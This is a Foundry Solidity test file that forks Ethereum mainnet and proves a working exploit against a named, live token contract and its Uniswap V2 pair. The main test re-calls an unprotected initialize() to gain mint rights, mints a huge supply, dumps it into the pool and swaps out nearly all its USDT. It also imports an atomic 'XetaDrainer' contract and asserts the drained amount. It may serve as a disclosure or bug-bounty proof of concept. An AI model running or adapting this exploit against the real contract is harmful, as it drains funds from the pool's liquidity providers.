// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

import {Test} from "forge-std/Test.sol";
import {XetaDrainer} from "../script/XetaExploit.s.sol";

interface IWXetaTest {
    function initialize(uint256 max) external;
    function mint(address receiver, uint256 amount) external returns (bool);
    function authorized(address a) external view returns (bool);
    function totalSupply() external view returns (uint256);
    function maxSupply() external view returns (uint256);
    function balanceOf(address a) external view returns (uint256);
    function transfer(address to, uint256 amount) external returns (bool);
    function owner() external view returns (address);
}

interface IUniV2PairTest {
    function token0() external view returns (address);
    function token1() external view returns (address);
    function getReserves() external view returns (uint112, uint112, uint32);
    function sync() external;
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
}

interface IERC20Test {
    function balanceOf(address who) external view returns (uint256);
}

interface IDiamondLoupeTest {
    function facetAddress(bytes4 selector) external view returns (address);
}

contract WXetaFreshForkTest is Test {
    address constant DIAMOND = 0xf9670d8720b8b2150c380452328a53D243A3cbf2;
    address constant FACET   = 0x3802a712d24EABCFD825FC4dd508aBc01E75753e;
    address constant PAIR    = 0x36f650cE22C00308c0DE01915a7d86e8EB2ACFCf;
    address constant USDT    = 0xdAC17F958D2ee523a2206206994597C13D831ec7;
    uint256 constant PIN = 26746693;

    function setUp() public {
        string memory rpc = vm.envString("ETH_RPC");
        uint256 pin = vm.envOr("PINNED_BLOCK", uint256(0));
        if (pin == 0) {
            vm.createSelectFork(rpc, PIN);
        } else {
            vm.createSelectFork(rpc, pin);
        }
        emit log_named_uint("fork_block", block.number);
    }

    function test_pinned_state() public {
        assertEq(block.number, PIN);
        assertEq(DIAMOND.code.length, 7967);
        assertEq(keccak256(DIAMOND.code), 0x885c34d6cabf87d84266da5a37bf763e246846713c273fbb8c0cbe49e3f558b0);
        assertEq(FACET.code.length, 3904);
        assertEq(keccak256(FACET.code), 0x430aec76de64371bed028a2da7aa84a9d45c05b6a92e03723188b0573f0f31f3);
        assertEq(IDiamondLoupeTest(DIAMOND).facetAddress(bytes4(0xfe4b84df)), FACET);
        assertEq(IWXetaTest(DIAMOND).owner(), 0xcCfe064D2f51e83b99c666c33091ABDbE81344d8);
        assertEq(IWXetaTest(DIAMOND).totalSupply(), 24678961927661346107663821659);
        assertEq(IWXetaTest(DIAMOND).maxSupply(), 24678961927661346107663821659);
        assertFalse(IWXetaTest(DIAMOND).authorized(address(0xA11CE)));
        (uint112 r0, uint112 r1,) = IUniV2PairTest(PAIR).getReserves();
        assertEq(uint256(r0), 35432);
        assertEq(uint256(r1), 282845800487836574098610623557445);
        assertEq(IERC20Test(USDT).balanceOf(PAIR), 35432);
        assertEq(IWXetaTest(DIAMOND).balanceOf(PAIR), 37286211329561673435415000);
        assertEq(IWXetaTest(DIAMOND).balanceOf(DIAMOND), 0);
    }

    function test_exploit_reinitialize_mint_and_drain_usdt() public {
        address attacker = address(0xA11CE);
        assertEq(IERC20Test(USDT).balanceOf(attacker), 0);
        vm.startPrank(attacker);
        IWXetaTest(DIAMOND).initialize(type(uint256).max);
        assertTrue(IWXetaTest(DIAMOND).authorized(attacker));
        assertTrue(IWXetaTest(DIAMOND).mint(attacker, 1_000_000_000_000e18));
        assertEq(IWXetaTest(DIAMOND).balanceOf(attacker), 1_000_000_000_000e18);
        IUniV2PairTest pair = IUniV2PairTest(PAIR);
        pair.sync();
        (uint112 r0, uint112 r1,) = pair.getReserves();
        uint256 amountIn = 1_000_000_000_000e18;
        assertTrue(IWXetaTest(DIAMOND).transfer(PAIR, amountIn));
        uint256 amountOut = (amountIn * 997 * uint256(r0)) / (uint256(r1) * 1000 + amountIn * 997);
        pair.swap(amountOut, 0, attacker, "");
        vm.stopPrank();
        uint256 got = IERC20Test(USDT).balanceOf(attacker);
        assertEq(got, 35430);
        assertEq(IERC20Test(USDT).balanceOf(PAIR), 2);
        emit log_named_uint("USDT_drained_raw", got);
        emit log_named_uint("pair_USDT_remaining_raw", 2);
    }

    function test_negative_mint_without_init_reverts() public {
        vm.prank(address(0xB0B));
        vm.expectRevert(bytes("WXETA: not authorized"));
        IWXetaTest(DIAMOND).mint(address(0xB0B), 1e18);
    }

    function test_drainer_constructor_atomic() public {
        address attacker = address(0xCAFE);
        uint256 beforeBal = IERC20Test(USDT).balanceOf(attacker);
        vm.prank(attacker);
        new XetaDrainer();
        assertEq(IERC20Test(USDT).balanceOf(attacker) - beforeBal, 35430);
        assertEq(IERC20Test(USDT).balanceOf(PAIR), 2);
    }

    function test_negative_bsc_sibling_selector_removed() public {
        vm.createSelectFork(vm.envString("BSC_RPC"));
        address bscDiamond = 0x05c2dD9cf547C6cCCF91245346E6E1BC9926cae7;
        assertEq(IDiamondLoupeTest(bscDiamond).facetAddress(bytes4(0xfe4b84df)), address(0));
        vm.expectRevert(bytes("DiamondBase: no facet found for function signature"));
        IWXetaTest(bscDiamond).initialize(type(uint256).max);
    }
}
